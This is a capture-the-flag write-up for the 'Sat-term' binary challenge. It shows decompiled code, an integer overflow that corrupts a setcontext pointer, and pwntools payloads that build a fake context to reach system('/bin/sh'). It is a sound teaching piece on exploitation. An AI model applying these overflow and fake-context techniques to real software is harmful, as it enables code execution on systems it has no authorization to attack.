# Sat-term
## Security check
![alt text](./assets/image-1.png)

## Exploitation
The challenge mainly use `setcontext` to switch between `main` and chosen `function`. It first allows user to input about `0x3D0` bytes on global buffer `input` to choose one of those given options:
```c
SAT-TERM by COSMOLINE
##################################################
AVAILABLE OPERATIONS:
* STATUS
* SETTINGS
* DIAGNOSE
> 
```

### Heap leak - skippable
We can easily get heap leak by choose `DIAGNOSE`, this simply expose some informations of current program. Most importantly, it malloc once then print the address of returned heap address directly to the user:

```c
unsigned __int64 operation_diagnose()
{
  
  printf(format: "PASSWORD> ");
  fgets(s: input, n: 20, stream: stdin);
  input[strcspn(s: input, reject: "\n")] = 0;
  if ( strcmp(s1: input, s2: "COSMOLINE") )
  {
    puts(s: "PASSWORD INCORRECT");
    setcontext(ucp: &main_ctx);
 
  v2 = malloc(size: 0x7Bu);
  if ( v2 )
    v0 = "SUCCESS";
  else
    v0 = "FAIL";
  printf(format: "MALLOC %s (%p)\n", v0, v2);
  free(ptr: v2);
  setcontext(ucp: &main_ctx);
  return v4 - __readfsqword(0x28u);
}
```

![alt text](./assets/image.png)
> The actual exploit doesn't need this address so that part just for fun :3

### Setcontext to shell
The real bug that matter is an integer overflow inside `operation_settings`

```c
typedef struct nav{
    long apoapsis;
    long periapsis;
    long orbit_incline;
    int safe_mode_opt;
    int downlink;
} nav;

unsigned __int64 operation_settings()
{
  printf(format: "CHANGE [Y/N]: ");
  __isoc23_scanf(a1: " %c", &choice);
  if ( choice != 'Y' )
    setcontext(ucp: &main_ctx);
  ...
  __isoc23_scanf(a1: "%lu", &nav_data.downlink);// integer overflow
  ...
  setcontext(ucp: &main_ctx);
  return v3 - __readfsqword(0x28u);
}
```
The `downlink` field is sized only 4 bytes, which allows us to overflow 4 bytes to the next field. Tracing in `GDB`, the overflowed field is `lower 4 bytes` of `contexts`. This allows me to completely overwrite the pointer inside that field with another one point to controlled area as a fake `setcontext pointer`. Thus control the flow of the program when it call `setcontext`

![alt text](./assets/image-2.png)

Get back from `main`, I can control datas inside `input field` with the maximum size of `976 (0x3D0)` bytes, That's more than enough to create a fake setcontext field. From what I have got, the next step is simply overwrite the vuln field:

```py
sa(b'> ', b'SETTINGS')
sla(b'CHANGE [Y/N]: ', b'Y')
sla(b'APOAPSIS: ', b'1')
sla(b'PERIAPSIS: ', b'2')
sla(b'ORBIT INCLINE: ', b'3')
sla(b'DOWNLINK SYNCHRONIZATION MS: ', b'18085355664179190')
sla(b'SATELLITE SAFE MODE [Y/N]: ', b'Y')
```

![alt text](./assets/image-3.png)

After this, it switches to our `main` and waiting for the next `setcontext`. In this step, I use this payload to choose the `fake context` and `develop the fake context` at the same time in `input`:
```py

bss= 0x404000
bof = flat(
    b'STATUS\0\0',
    b'flag.txt',
    b'\0'*0x60,
    0, #rdi
    exe.sym.input, # rsi
    bss+0xfa0-8, #rbp
    0,
    0x1000, # rdx
    b'\0'*0x10, # rcx 0x98
    bss+0xfa0, # rsp
    exe.sym.main+203 , # saved rip 1 - read 
    b'\0'*0x30,
    p64(0x404180 ), # saved rip 2
    b'\0'*0x210, # pad
)
sa(b'> ', bof)
```
![alt text](./assets/image-4.png)

In this step, I set up to call `read(0, &input, 0x1000)` to set up a leak chain because the `input` because I tried to build a small ROP chain to leak `libc` in here:
![alt text](./assets/image-5.png)
> The whole reason I have to control `rsp` and `rbp` almost at the end of `bss` is during `puts` operation, the `rsp` or `rbp` keeps went to `read only (ro)` field, giving segfaults signal to the program. To fix this, I have to try my best to control the rsp and rbp as high as possible to continue the exploit

Finally, just control the `setcontext` again to execute `system('/bin/sh')` and I'll get my desired shell

![alt text](./assets/image-6.png)